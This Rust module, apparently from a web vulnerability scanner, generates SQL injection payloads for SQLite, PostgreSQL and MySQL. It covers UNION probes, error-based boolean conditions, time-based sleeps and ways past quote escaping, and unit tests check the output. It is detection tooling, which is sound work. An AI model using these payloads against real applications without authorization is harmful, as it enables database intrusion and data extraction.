//! The attacks that fit a place in an SQL statement.
//!
//! Each place gets at most three, and each attack belongs to one of three proofs: a number that
//! only the database can have computed, answers that follow the truth of a condition, and delays
//! that follow the length of a sleep. A database that was started for the test is empty, so none of
//! them needs a row: a UNION brings its own, and a condition can also be put where the database
//! works it out before it looks at any row, with an error on its false side. Nothing here deletes
//! or widens anything: in a statement that writes, the attack narrows the rows further.

use super::arrives::{Clause, Kind, SqlPlace};

/// The database behind the app.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Dialect {
    Sqlite,
    Postgres,
    Mysql,
}

/// Which proof an attack belongs to.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Proof {
    /// The answer holds the product of two numbers that the request carries.
    Computed,
    /// The answers split by whether a condition is true. `plain`: the side that the plain value
    /// belongs to.
    Condition { plain: bool },
    /// The answer is as late as the sleep is long.
    Sleep,
}

/// One attack: a text with places for what changes from request to request.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Form {
    pub proof: Proof,
    /// `{id}` is a value of its own for each request, `{math}` the product, `{if}` the condition,
    /// `{s}` the seconds of a sleep.
    text: String,
    /// The value without the attack.
    plain: String,
}

impl Form {
    fn new(proof: Proof, text: String, plain: &str) -> Self {
        Self {
            proof,
            text,
            plain: plain.to_owned(),
        }
    }

    pub fn plain(&self, id: u32) -> String {
        self.plain.replace("{id}", &id.to_string())
    }

    /// The value with the product of `a` and `b` written as a multiplication.
    pub fn computed(&self, id: u32, (a, b): (u64, u64)) -> String {
        self.text
            .replace("{id}", &id.to_string())
            .replace("{math}", &format!("({a}*{b})"))
    }

    /// The value with a condition that is `truth`. Both sides are written alike: only who works out
    /// the product knows which is which, so a filter for `1=1` cannot tell them apart.
    pub fn condition(&self, id: u32, truth: bool, (a, b): (u64, u64)) -> String {
        let product = a * b + u64::from(!truth);
        self.text
            .replace("{id}", &id.to_string())
            .replace("{if}", &format!("{a}*{b}={product}"))
    }

    /// The value that lets the database sleep so many seconds, but only if a condition as above is
    /// true: an app that waits itself, for as long as a number in the value says, does so in both.
    pub fn sleep(&self, id: u32, truth: bool, (a, b): (u64, u64), seconds: u64) -> String {
        let product = a * b + u64::from(!truth);
        let length = format!("CASE WHEN {a}*{b}={product} THEN {seconds} ELSE 0 END");
        self.text
            .replace("{id}", &id.to_string())
            .replace("{s}", &length)
    }
}

/// The attacks for a place in the order in which they are tried. `lost`: the signs that do not
/// arrive as they are sent; an attack that needs one of them is not offered.
pub fn forms(place: &SqlPlace, dialect: Dialect, lost: &str) -> Vec<Form> {
    if place.quote.is_some_and(|quote| lost.contains(quote)) {
        return Vec::new();
    }
    let forms = match dialect {
        Dialect::Sqlite => sqlite(place),
        Dialect::Postgres => postgres(place),
        Dialect::Mysql => mysql(place),
    };
    forms
        .into_iter()
        .filter(|form| {
            // Without its quotes, spaces or parentheses an attack is another text.
            !form.text.contains(|sign| {
                place.quote != Some(sign)
                    && matches!(sign, '\'' | '"' | '`' | ')' | ' ')
                    && lost.contains(sign)
            })
        })
        .collect()
}

/// Whether a database lets a text end although the app puts `guard` in front of each quote. For
/// SQLite and PostgreSQL a backslash is an ordinary sign; for MySQL it takes the meaning from the
/// next one, also from the guard, unless it does not arrive itself.
pub fn ends(dialect: Dialect, guard: Option<char>, backslash_arrives: bool) -> bool {
    match dialect {
        Dialect::Sqlite | Dialect::Postgres => guard == Some('\\'),
        Dialect::Mysql => guard.is_some() && backslash_arrives,
    }
}

/// The attacks for a text that [`ends`] in spite of the guard. They hold one quote, and a comment
/// takes what follows it.
pub fn past_a_guard(place: &SqlPlace, dialect: Dialect) -> Vec<Form> {
    if place.quote != Some('\'') || place.clause != Clause::Where {
        return Vec::new();
    }
    let rest = format!("=1{} -- x", ")".repeat(place.closers + place.outer));
    let (start, check, nap) = match dialect {
        Dialect::Sqlite => {
            let one = |form: &Form| form.text.matches('\'').count() == 1;
            return sqlite(place).into_iter().filter(one).collect();
        }
        Dialect::Postgres => (
            "{id}' AND ",
            "(CASE WHEN {if} THEN 1 ELSE 1/0 END)",
            "(SELECT 1 FROM pg_sleep({s}))",
        ),
        Dialect::Mysql => (
            "{id}\\' AND ",
            "IF({if},1,(SELECT 1 UNION SELECT 2))",
            "(SELECT 1 FROM (SELECT SLEEP({s}))jssx)",
        ),
    };
    let form = |proof, what: &str| Form::new(proof, format!("{start}{what}{rest}"), "{id}");
    vec![
        form(Proof::Condition { plain: true }, check),
        form(Proof::Sleep, nap),
    ]
}

/// The value before the attack: a text or a number that no row has, and the quote that ends it.
fn opening(place: &SqlPlace) -> String {
    match place.quote {
        Some(quote) => format!("{{id}}{quote}"),
        None => "0".to_owned(),
    }
}

/// An ordinary value for the place. `column`: one that every table of the database has.
fn ordinary(place: &SqlPlace, column: &str) -> String {
    let order = matches!(place.clause, Clause::Order | Clause::Group);
    match place.quote {
        Some(_) if order => column.to_owned(),
        Some(_) => "{id}".to_owned(),
        None if place.direction => "ASC".to_owned(),
        None if order || matches!(place.clause, Clause::Limit | Clause::Columns) => "1".to_owned(),
        None => "0".to_owned(),
    }
}

/// The ordinary value of a list to order by, with the direction that follows it in the statement:
/// what is put behind it takes that word for itself.
fn ordered(place: &SqlPlace, plain: &str) -> String {
    let quote = place.quote.map(String::from).unwrap_or_default();
    let direction = if place.descending && !place.direction {
        " DESC"
    } else {
        ""
    };
    format!("{plain}{quote}{direction}")
}

const SQLITE_ERROR: &str = "abs(-9223372036854775808)";

fn sqlite(place: &SqlPlace) -> Vec<Form> {
    let plain = ordinary(place, "rowid");
    let start = opening(place);
    // A comment that never ends hides the rest of the statement, also on the lines below. Every
    // parenthesis before it has to be closed first.
    let inner = ")".repeat(place.closers);
    let end = format!("{} /*x", ")".repeat(place.outer));
    let most = place.limit.unwrap_or(1000);
    let limit = format!("LIMIT (CASE WHEN {{if}} THEN {most} ELSE {SQLITE_ERROR} END){end}");
    let never = format!("rowid IN (SELECT CASE WHEN {{if}} THEN -1 ELSE {SQLITE_ERROR} END){end}");
    let text = format!("'||(CASE WHEN {{if}} THEN '' ELSE {SQLITE_ERROR} END)||'");
    let number = format!("(CASE WHEN {{if}} THEN 0 ELSE {SQLITE_ERROR} END)");
    let truth = |text: String| Form::new(Proof::Condition { plain: true }, text, &plain);
    let row = |text: String| Form::new(Proof::Condition { plain: false }, text, &plain);
    let math = |text: String| Form::new(Proof::Computed, text, &plain);
    let single = place.quote == Some('\'');
    match (place.kind, place.clause) {
        (Kind::Select, Clause::Where) => {
            let mut forms = Vec::new();
            if let Some(columns) = place.columns {
                let cells = vec!["{math}"; columns].join(",");
                forms.push(math(format!(
                    "{start}{inner} UNION ALL SELECT {cells}{end}"
                )));
                let cells = vec!["1"; columns].join(",");
                forms.push(row(format!(
                    "{start}{inner} UNION ALL SELECT {cells} FROM (SELECT 1 AS jssone) jssx \
                     WHERE {{if}}{end}"
                )));
            } else if let Some(table) = &place.table {
                forms.push(row(format!(
                    "{start}{inner} UNION ALL SELECT jssf.* FROM (SELECT 1 AS jssone) jssx \
                     LEFT JOIN {table} jssf ON 0 WHERE {{if}}{end}"
                )));
            }
            forms.push(truth(format!("{start}{inner} {limit}")));
            // Where an error looks like an empty answer, the rows that the app has tell.
            if place.columns.is_none() {
                forms.push(row(format!("{start}{inner} OR {{if}}{end}")));
            }
            forms
        }
        (Kind::Select, Clause::Order | Clause::Group) => {
            vec![truth(format!("{}{inner} {limit}", ordered(place, &plain)))]
        }
        (Kind::Select, Clause::Limit) if place.quote.is_none() => vec![truth(format!(
            "(CASE WHEN {{if}} THEN 1 ELSE {SQLITE_ERROR} END)"
        ))],
        (Kind::Select, Clause::Columns) if place.quote.is_none() => {
            let mut forms = vec![math(format!("{{math}} AS jssv{inner}{end}"))];
            if let Some(table) = &place.table {
                forms.push(truth(format!("1{inner} FROM {table} {limit}")));
            }
            forms
        }
        (Kind::Select, Clause::Table) if place.quote.is_none() => {
            vec![math(format!("(SELECT {}) jssx{end}", named(place)))]
        }
        (Kind::Select, Clause::Table) => vec![Form::new(
            Proof::Condition { plain: true },
            format!("sqlite_master{} {limit}", place.quote.unwrap_or('"')),
            "sqlite_master",
        )],
        (Kind::Insert, Clause::Values) if single => vec![
            math("{id}'||{math}||'".to_owned()),
            truth(format!("{{id}}{text}")),
        ],
        (Kind::Insert, Clause::Values) if place.quote.is_none() => {
            vec![math("{math}".to_owned()), truth(number)]
        }
        (Kind::Update, Clause::Set) => vec![truth(format!("{start}{inner} WHERE {never}"))],
        (Kind::Update | Kind::Delete, Clause::Where) if single => {
            vec![truth(format!("{{id}}{text}'{inner} AND {never}"))]
        }
        (Kind::Update | Kind::Delete, Clause::Where) if place.quote.is_none() => {
            vec![truth(format!("{number}{inner} AND {never}"))]
        }
        _ => Vec::new(),
    }
}

/// PostgreSQL works out a condition made of numbers while it plans the statement, so its error
/// comes in every place, also with no row in the table.
fn postgres(place: &SqlPlace) -> Vec<Form> {
    const TRUE: &str = "(CASE WHEN {if} THEN 1 ELSE 1/0 END)";
    const JOINED: &str = "{id}'||(CASE WHEN {if} THEN '' ELSE (1/0)::text END)||'";
    let plain = ordinary(place, "ctid");
    let truth = |text: String| Form::new(Proof::Condition { plain: true }, text, &plain);
    let sleep = |text: &str| Form::new(Proof::Sleep, text.to_owned(), &plain);
    let inner = ")".repeat(place.closers);
    let end = format!("{} -- ", ")".repeat(place.outer));
    match (place.quote, place.clause) {
        (Some('\''), Clause::Values | Clause::Set) => vec![
            truth(JOINED.to_owned()),
            if place.clause == Clause::Set {
                sleep(&format!(
                    "{{id}}' WHERE (SELECT 1 FROM pg_sleep({{s}}))=0{end}"
                ))
            } else {
                sleep("{id}'||(SELECT '' FROM pg_sleep({s}))||'")
            },
        ],
        (Some('\''), Clause::Where) => vec![
            // In a list (`IN ('…')`) or as an argument the value is a text, and has to stay one.
            truth(if place.closers > 0 {
                JOINED.to_owned()
            } else {
                format!("{{id}}' AND {TRUE}=1 AND '1' LIKE '1")
            }),
            sleep("{id}' AND (SELECT 1 FROM pg_sleep({s}))=1 AND '1' LIKE '1"),
        ],
        (Some('"'), Clause::Order) => vec![truth(format!(
            "{}, {TRUE}, \"{plain}",
            ordered(place, &plain)
        ))],
        (None, Clause::Order | Clause::Group) => {
            let first = ordered(place, &plain);
            let mut forms = vec![truth(format!("{first}, {TRUE}"))];
            if place.clause == Clause::Order {
                forms.push(sleep(&format!(
                    "{first}{inner} LIMIT (SELECT 1 FROM pg_sleep({{s}})){end}"
                )));
            }
            forms
        }
        (None, Clause::Table) if place.kind == Kind::Select => vec![Form::new(
            Proof::Computed,
            format!("(SELECT {}) jssx{end}", named(place)),
            &plain,
        )],
        (None, Clause::Limit | Clause::Columns) => vec![
            truth(TRUE.to_owned()),
            sleep("(SELECT 1 FROM pg_sleep({s}))"),
        ],
        (None, Clause::Where | Clause::Values | Clause::Set) => vec![
            truth("(CASE WHEN {if} THEN 0 ELSE 1/0 END)".to_owned()),
            if place.clause == Clause::Where && place.closers == 0 {
                sleep("0 AND (SELECT 1 FROM pg_sleep({s}))=1")
            } else {
                sleep("(SELECT 0 FROM pg_sleep({s}))")
            },
        ],
        _ => Vec::new(),
    }
}

/// MySQL and MariaDB run a subquery that needs no row of the statement before they look at any, and
/// refuse one that gives two rows where a single value is wanted.
fn mysql(place: &SqlPlace) -> Vec<Form> {
    let known = place.names.first().map_or("id", String::as_str);
    let plain = ordinary(place, known);
    let truth = |text: String| Form::new(Proof::Condition { plain: true }, text, &plain);
    let sleep = |text: String| Form::new(Proof::Sleep, text, &plain);
    let math = |text: String| Form::new(Proof::Computed, text, &plain);
    let check = |good: &str| format!("IF({{if}},{good},(SELECT 1 UNION SELECT 2))");
    let nap = |good: &str| format!("(SELECT {good} FROM (SELECT SLEEP({{s}}))jssx)");
    let inner = ")".repeat(place.closers);
    // Without a sign behind the space, an app that trims the value ends the comment.
    let end = format!("{} -- x", ")".repeat(place.outer));
    match (place.quote, place.clause) {
        (Some(q @ ('\'' | '"')), Clause::Values | Clause::Set) => vec![
            math(format!("{{id}}{q}+{{math}}+{q}0")),
            truth(format!("{{id}}{q}+{}+{q}0", check("0"))),
            sleep(format!("{{id}}{q}+{}+{q}0", nap("0"))),
        ],
        (Some(q @ ('\'' | '"')), Clause::Where) => {
            let tail = format!("=1 AND {q}1{q} LIKE {q}1");
            let mut forms = vec![
                truth(format!("{{id}}{q} AND {}{tail}", check("1"))),
                sleep(format!("{{id}}{q} AND {}{tail}", nap("1"))),
            ];
            if let Some(columns) = place.columns.filter(|_| place.kind == Kind::Select) {
                let cells = vec!["{math}"; columns].join(",");
                forms.insert(
                    0,
                    math(format!("{{id}}{q}{inner} UNION ALL SELECT {cells}{end}")),
                );
            }
            forms
        }
        (Some('`'), Clause::Order) => vec![truth(format!(
            "{}, {}, `{plain}",
            ordered(place, &plain),
            check("1")
        ))],
        (None, Clause::Order | Clause::Group) => {
            let first = ordered(place, &plain);
            vec![
                truth(format!("{first}, {}", check("1"))),
                sleep(format!("{first}, {}", nap("1"))),
            ]
        }
        (None, Clause::Table) if place.kind == Kind::Select => {
            vec![math(format!("(SELECT {}) jssx{end}", named(place)))]
        }
        (None, Clause::Columns) => vec![truth(check("1")), sleep(nap("1"))],
        (None, Clause::Where | Clause::Values | Clause::Set) => {
            vec![truth(check("0")), sleep(nap("0"))]
        }
        _ => Vec::new(),
    }
}

/// The columns that the statement asks its table for, each with the product.
fn named(place: &SqlPlace) -> String {
    let mut names: Vec<&str> = place.names.iter().map(String::as_str).collect();
    names.dedup();
    if names.is_empty() {
        names.push("jssv");
    }
    let columns: Vec<String> = names
        .iter()
        .map(|name| format!("{{math}} AS {name}"))
        .collect();
    columns.join(", ")
}

#[cfg(test)]
mod tests {
    use super::super::arrives::sql_place;
    use super::*;

    const ALL: [Dialect; 3] = [Dialect::Sqlite, Dialect::Postgres, Dialect::Mysql];

    fn at(statement: &str) -> SqlPlace {
        let (before, after) = statement.split_once('@').unwrap();
        sql_place(before, after).unwrap()
    }

    #[test]
    fn the_places_of_a_select_have_an_attack_in_each_database() {
        for statement in [
            "SELECT a, b FROM t WHERE a = '@'",
            "SELECT * FROM t WHERE a LIKE '%@%'",
            "SELECT * FROM t WHERE id = @",
            "SELECT * FROM t WHERE id IN (@)",
            "SELECT * FROM t ORDER BY @ DESC",
            "SELECT * FROM t ORDER BY a @",
            "SELECT * FROM @",
            "INSERT INTO t (a) VALUES ('@')",
            "INSERT INTO t (a) VALUES (@)",
            "UPDATE t SET a = '@'",
            "DELETE FROM t WHERE a = '@'",
            "DELETE FROM t WHERE id = @",
        ] {
            for dialect in ALL {
                let forms = forms(&at(statement), dialect, "");
                assert!((1..=3).contains(&forms.len()), "{statement} {dialect:?}");
                // No attack without a proof that its request can carry.
                for form in &forms {
                    let holds = |text: &str| form.text.contains(text);
                    assert!(match form.proof {
                        Proof::Computed => holds("{math}"),
                        Proof::Condition { .. } => holds("{if}"),
                        Proof::Sleep => holds("{s}"),
                    });
                }
            }
        }
    }

    #[test]
    fn a_text_in_a_list_stays_a_text_for_postgres() {
        for statement in [
            "SELECT * FROM t WHERE a IN ('@')",
            "SELECT * FROM t WHERE a IN ('x','@','y')",
            "SELECT * FROM t WHERE a = lower('@')",
        ] {
            let form = forms(&at(statement), Dialect::Postgres, "").remove(0);
            assert_eq!(form.proof, Proof::Condition { plain: true });
            // `'…' AND …` is no text, and PostgreSQL refuses it whatever the condition says.
            assert!(form.text.starts_with("{id}'||("), "{}", form.text);
            assert!(form.text.ends_with(")||'"), "{}", form.text);
        }
    }

    #[test]
    fn a_quote_that_does_not_arrive_leaves_no_attack() {
        for dialect in ALL {
            let single = at("SELECT * FROM t WHERE a = '@'");
            assert!(forms(&single, dialect, "'").is_empty());
            // Without any of the signs nothing can be written into a number either.
            let number = at("SELECT * FROM t WHERE id = @");
            assert!(forms(&number, dialect, "'\"`)\\;-- ").is_empty());
        }
    }

    #[test]
    fn a_guard_in_front_of_the_quote_holds_in_some_databases_only() {
        use Dialect::{Mysql, Postgres, Sqlite};
        let doubled = Some('\'');
        let escaped = Some('\\');
        assert!([Sqlite, Postgres].map(|it| ends(it, escaped, false)) == [true, true]);
        assert!([Sqlite, Postgres].map(|it| ends(it, doubled, true)) == [false, false]);
        assert!([escaped, doubled].map(|it| ends(Mysql, it, true)) == [true, true]);
        assert!([escaped, doubled].map(|it| ends(Mysql, it, false)) == [false, false]);
        assert!(ALL.iter().all(|it| !ends(*it, None, true)));

        let place = at("SELECT * FROM t WHERE (a = '@' AND b = 1)");
        for dialect in ALL {
            let forms = past_a_guard(&place, dialect);
            assert!(!forms.is_empty());
            for form in forms {
                assert_eq!(form.text.matches('\'').count(), 1, "{}", form.text);
                assert!(form.text.contains(") "), "{}", form.text);
            }
        }
        assert!(past_a_guard(&at("INSERT INTO t VALUES ('@')"), Postgres).is_empty());
    }

    #[test]
    fn a_statement_that_writes_is_only_narrowed() {
        for statement in [
            "DELETE FROM t WHERE a = '@'",
            "DELETE FROM t WHERE id = @",
            "UPDATE t SET a = 1 WHERE b = '@'",
        ] {
            for dialect in ALL {
                for form in forms(&at(statement), dialect, "") {
                    assert!(!form.text.contains(" OR "), "{statement} {}", form.text);
                }
            }
        }
    }

    #[test]
    fn both_sides_of_a_condition_are_written_alike() {
        let place = at("SELECT * FROM t WHERE a = '@'");
        let form = forms(&place, Dialect::Postgres, "").remove(0);
        assert_eq!(form.proof, Proof::Condition { plain: true });
        let value = |truth| form.condition(7, truth, (2_200_000_123, 1009));
        assert_eq!(
            value(true),
            "7' AND (CASE WHEN 2200000123*1009=2219800124107 THEN 1 ELSE 1/0 END)=1 \
             AND '1' LIKE '1"
        );
        assert_eq!(value(false), value(true).replace("124107", "124108"));
        assert_eq!(form.plain(7), "7");
    }

    #[test]
    fn a_sleep_depends_on_a_condition_and_nothing_else_differs() {
        let place = at("SELECT * FROM t WHERE a = '@'");
        for dialect in [Dialect::Postgres, Dialect::Mysql] {
            let form = forms(&place, dialect, "").pop().unwrap();
            assert_eq!(form.proof, Proof::Sleep);
            let value = |truth| form.sleep(7, truth, (2_200_000_123, 1009), 6);
            assert!(
                value(true).contains("CASE WHEN 2200000123*1009=2219800124107 THEN 6 ELSE 0 END")
            );
            assert_eq!(value(false), value(true).replace("124107", "124108"));
        }
    }

    #[test]
    fn what_stands_behind_a_list_to_order_by_stays() {
        let place = at("SELECT * FROM t ORDER BY @ DESC LIMIT 20");
        let form = forms(&place, Dialect::Sqlite, "").remove(0);
        // The direction and the number of rows are in the comment now, so they are said before.
        assert!(
            form.text
                .starts_with("1 DESC LIMIT (CASE WHEN {if} THEN 20 ")
        );
        assert_eq!(form.plain(7), "1");
        let quoted = at("SELECT * FROM t ORDER BY \"@\"");
        let form = forms(&quoted, Dialect::Sqlite, "").remove(0);
        assert!(form.text.starts_with("rowid\" LIMIT "));
        assert_eq!(form.plain(7), "rowid");
    }

    #[test]
    fn every_parenthesis_around_the_value_is_closed() {
        let place = at("SELECT * FROM (SELECT a FROM t WHERE (b = 1 AND c IN ('@'))) x");
        for form in forms(&place, Dialect::Sqlite, "") {
            assert!(form.text.contains("{id}')) "), "{}", form.text);
            assert!(form.text.ends_with(") /*x"), "{}", form.text);
        }
    }
}
